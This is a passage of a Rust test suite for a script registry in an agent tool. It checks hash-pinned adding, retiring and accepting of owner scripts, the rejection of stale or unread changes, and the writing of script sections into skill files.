    assert_eq!(bench.jobs(), 1);
}

#[tokio::test]
async fn an_add_never_lands_over_a_script_that_it_did_not_read() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    // A taken name needs the hash of the script that it replaces.
    let refused = bench
        .scripts
        .add(&owner_script("echo-args", "echo two\n"), None);
    assert!(refused.unwrap_err().contains("Retire it first"));
    let stale = bench
        .scripts
        .add(&owner_script("echo-args", "echo two\n"), Some("00"));
    assert!(stale.unwrap_err().contains("changed since you read it"));
    let (_, scripts, _) = bench.listing();
    assert_eq!(
        scripts[0].sha256,
        sha256(ECHO.as_bytes()),
        "nothing changed"
    );
    let pinned = scripts[0].sha256.clone();
    bench
        .scripts
        .add(&owner_script("echo-args", "echo two\n"), Some(&pinned))
        .unwrap();
    let (_, scripts, _) = bench.listing();
    assert_eq!(scripts[0].sha256, sha256(b"echo two\n"));
    assert!(
        bench.folder().join(RETIRED).is_dir(),
        "the old file is kept"
    );
    // A replace of a name that no script has is refused too.
    let missing = bench
        .scripts
        .add(&owner_script("other", ECHO), Some(&pinned));
    assert!(missing.unwrap_err().contains("no accepted script"));
}

#[tokio::test]
async fn an_add_checks_the_name_runtime_description_and_code() {
    let bench = Bench::new(false);
    let bad_name = owner_script("../x", ECHO);
    assert!(bench.scripts.add(&bad_name, None).is_err());
    let bad_runtime = OwnerScript {
        runtime: "ruby",
        ..owner_script("echo-args", ECHO)
    };
    assert!(
        bench
            .scripts
            .add(&bad_runtime, None)
            .unwrap_err()
            .contains("ruby")
    );
    let no_description = OwnerScript {
        description: "  ",
        ..owner_script("echo-args", ECHO)
    };
    assert!(bench.scripts.add(&no_description, None).is_err());
    assert!(
        bench
            .scripts
            .add(&owner_script("echo-args", " \n"), None)
            .is_err()
    );
    let (_, scripts, _) = bench.listing();
    assert_eq!(scripts, []);
}

#[tokio::test]
async fn a_retire_with_a_hash_keeps_a_script_that_changed() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    let stale = bench.scripts.retire("echo-args", Some("00"));
    assert!(stale.unwrap_err().contains("changed since you read it"));
    assert_eq!(bench.listing().1.len(), 1, "the script stays");
    let pinned = sha256(ECHO.as_bytes());
    bench.scripts.retire("echo-args", Some(&pinned)).unwrap();
    assert_eq!(bench.listing().1, []);
}

/// ADR `skills-consolidate-before-accept`, step 3b: the accept, a run with
/// a code that the usage does not name and the retire each write the
/// section of a skill that marks the script. A skill that does not mark
/// it is not written.
#[cfg(feature = "skills")]
#[tokio::test]
async fn the_skills_that_mark_a_script_get_its_section() {
    let bench = Bench::new(false);
    let shelf = bench.dir.path().join("skills");
    crate::skills::write(
        &shelf,
        "walk-it",
        "Walk a repo.",
        "1. Read the repo.\n<!-- lg:script walk -->\n2. Report.",
        "mark",
    )
    .unwrap();
    crate::skills::write(&shelf, "other", "Other.", "Nothing to run.", "mark").unwrap();
    let other = std::fs::read_to_string(shelf.join("other").join("SKILL.md")).unwrap();
    bench.scripts.skills.set(Some(shelf.clone()));
    let read = || std::fs::read_to_string(shelf.join("walk-it").join("SKILL.md")).unwrap();

    let answer = bench
        .call(
            "propose_script",
            json!({"name": "walk", "purpose": "Serve a test.", "runtime": "sh", "description": "Walk.", "code": ECHO, "usage": repo_usage()}),
            "p1",
        )
        .await
        .unwrap();
    let id = answer["script_draft"].as_i64().unwrap();
    assert!(!read().contains("## Script walk"), "a draft writes nothing");
    bench.scripts.accept(id, &bench.digest(id)).unwrap();
    let accepted = read();
    assert!(accepted.contains("## Script walk\n"), "{accepted}");
    assert!(accepted.contains("Usage: `<repo>`"), "{accepted}");
    assert!(accepted.contains("| 3 | no such repo |"), "{accepted}");
    assert!(
        accepted.contains("<!-- /lg:script walk -->\n2. Report."),
        "{accepted}"
    );
    assert!(!accepted.contains("Warning"), "{accepted}");
    // The skill still loads, with the section in its body.
    let loaded = crate::skills::load(&shelf).unwrap();
    assert_eq!(loaded.skills.len(), 2, "{:?}", loaded.invalid);

    // The run exits 0, which the usage does not name.
    bench
        .call(
            "run_script",
            json!({"name": "walk", "args": ["acme/app"]}),
            "r1",
        )
        .await
        .unwrap();
    let warned = read();
    assert!(
        warned.contains("Warning: runs returned exit code 0, which the usage does not name."),
        "{warned}"
    );
    assert_eq!(warned.matches("## Script walk").count(), 1, "{warned}");

    // A skill that its section would push over the body limit of the
    // engine keeps its old text and stays loaded.
    let limit = autumn_harvest_agent::skill::MAX_SKILL_BODY_BYTES;
    let full = format!("<!-- lg:script walk -->\n{}", "x".repeat(limit - 40));
    crate::skills::write(&shelf, "full", "Full.", &full, "mark").unwrap();
    let before = std::fs::read_to_string(shelf.join("full").join("SKILL.md")).unwrap();
    bench.scripts.retire("walk", None).unwrap();
    assert_eq!(
        std::fs::read_to_string(shelf.join("full").join("SKILL.md")).unwrap(),
        before
    );
    assert_eq!(crate::skills::load(&shelf).unwrap().skills.len(), 3);
    let retired = read();
    assert!(
        retired.contains("No accepted script has this name"),
        "{retired}"
    );
    assert_eq!(
        std::fs::read_to_string(shelf.join("other").join("SKILL.md")).unwrap(),
        other,
        "a skill that marks no script is not written"
    );
}

/// Issue 202: a caller that writes the hash in upper-case hex sends the
/// same hash. The add, the retire and the accept each take it.
#[tokio::test]
async fn a_hash_in_upper_case_is_the_same_hash() {
    let bench = Bench::new(false);
    bench
        .scripts
        .add(&owner_script("echo-args", ECHO), None)
        .unwrap();
    let upper = sha256(ECHO.as_bytes()).to_ascii_uppercase();
    bench
        .scripts
        .add(&owner_script("echo-args", "echo two\n"), Some(&upper))
        .unwrap();
    assert_eq!(bench.listing().1[0].sha256, sha256(b"echo two\n"));
    let upper = sha256(b"echo two\n").to_ascii_uppercase();
    bench.scripts.retire("echo-args", Some(&upper)).unwrap();
    assert_eq!(bench.listing().1, []);
    let id = bench.propose("echo-args", ECHO, "p1").await;
    let upper = bench.digest(id).to_ascii_uppercase();
    assert_eq!(bench.scripts.accept(id, &upper).as_deref(), Ok("echo-args"));
    // A wrong hash in upper case is still a wrong hash.
    let wrong = sha256(b"other").to_ascii_uppercase();
    let error = bench.scripts.retire("echo-args", Some(&wrong)).unwrap_err();
    assert!(error.contains("changed since you read it"), "{error}");
}

/// Issue 202: a retire of a name that no script has says so, with or
/// without a hash. So a retry after a lost answer reads "gone", not
/// "changed".
#[tokio::test]
async fn a_retire_of_a_missing_script_says_that_no_script_has_the_name() {
    let bench = Bench::new(false);
    let any = sha256(ECHO.as_bytes());
    let error = bench.scripts.retire("nope", Some(&any)).unwrap_err();
    assert_eq!(error, "no accepted script is named nope");
    let plain = bench.scripts.retire("nope", None).unwrap_err();
    assert_eq!(plain, error, "the same answer with no hash");
    bench.accepted("echo-args", ECHO).await;
    bench.scripts.retire("echo-args", Some(&any)).unwrap();
    let again = bench.scripts.retire("echo-args", Some(&any)).unwrap_err();
    assert_eq!(again, "no accepted script is named echo-args");
}

/// Issue 202: an accept never replaces a script that the owner did not
/// read. An add after the read changes the digest of the draft, so the
/// press of the old page is refused and the added script stays.
#[tokio::test]
async fn an_accept_never_replaces_a_script_that_the_owner_did_not_read() {
    let bench = Bench::new(false);
    let id = bench.propose("fresh", ECHO, "p1").await;
    let (drafts, _, _) = bench.listing();
    assert!(!drafts[0].revises);
    let read = drafts[0].digest.clone();
    bench
        .scripts
        .add(&owner_script("fresh", "echo mine\n"), None)
        .unwrap();
    let (drafts, _, _) = bench.listing();
    assert!(drafts[0].revises);
    assert_ne!(drafts[0].digest, read, "the listing shows a new digest");
    let error = bench.scripts.accept(id, &read).unwrap_err();
    assert!(error.contains("changed since you read it"), "{error}");
    let (_, scripts, _) = bench.listing();
    assert_eq!(scripts[0].sha256, sha256(b"echo mine\n"), "the add stays");
    // A replace of the revised script changes the digest again.
    let read = drafts[0].digest.clone();
    let pinned = sha256(b"echo mine\n");
    bench
        .scripts
        .add(&owner_script("fresh", "echo other\n"), Some(&pinned))
        .unwrap();
    assert!(bench.scripts.accept(id, &read).is_err());
    // An accept with the digest that the listing shows now goes through.
    let current = bench.listing().0[0].digest.clone();
    assert_eq!(bench.scripts.accept(id, &current).as_deref(), Ok("fresh"));
    assert_eq!(bench.listing().1[0].sha256, sha256(ECHO.as_bytes()));
}
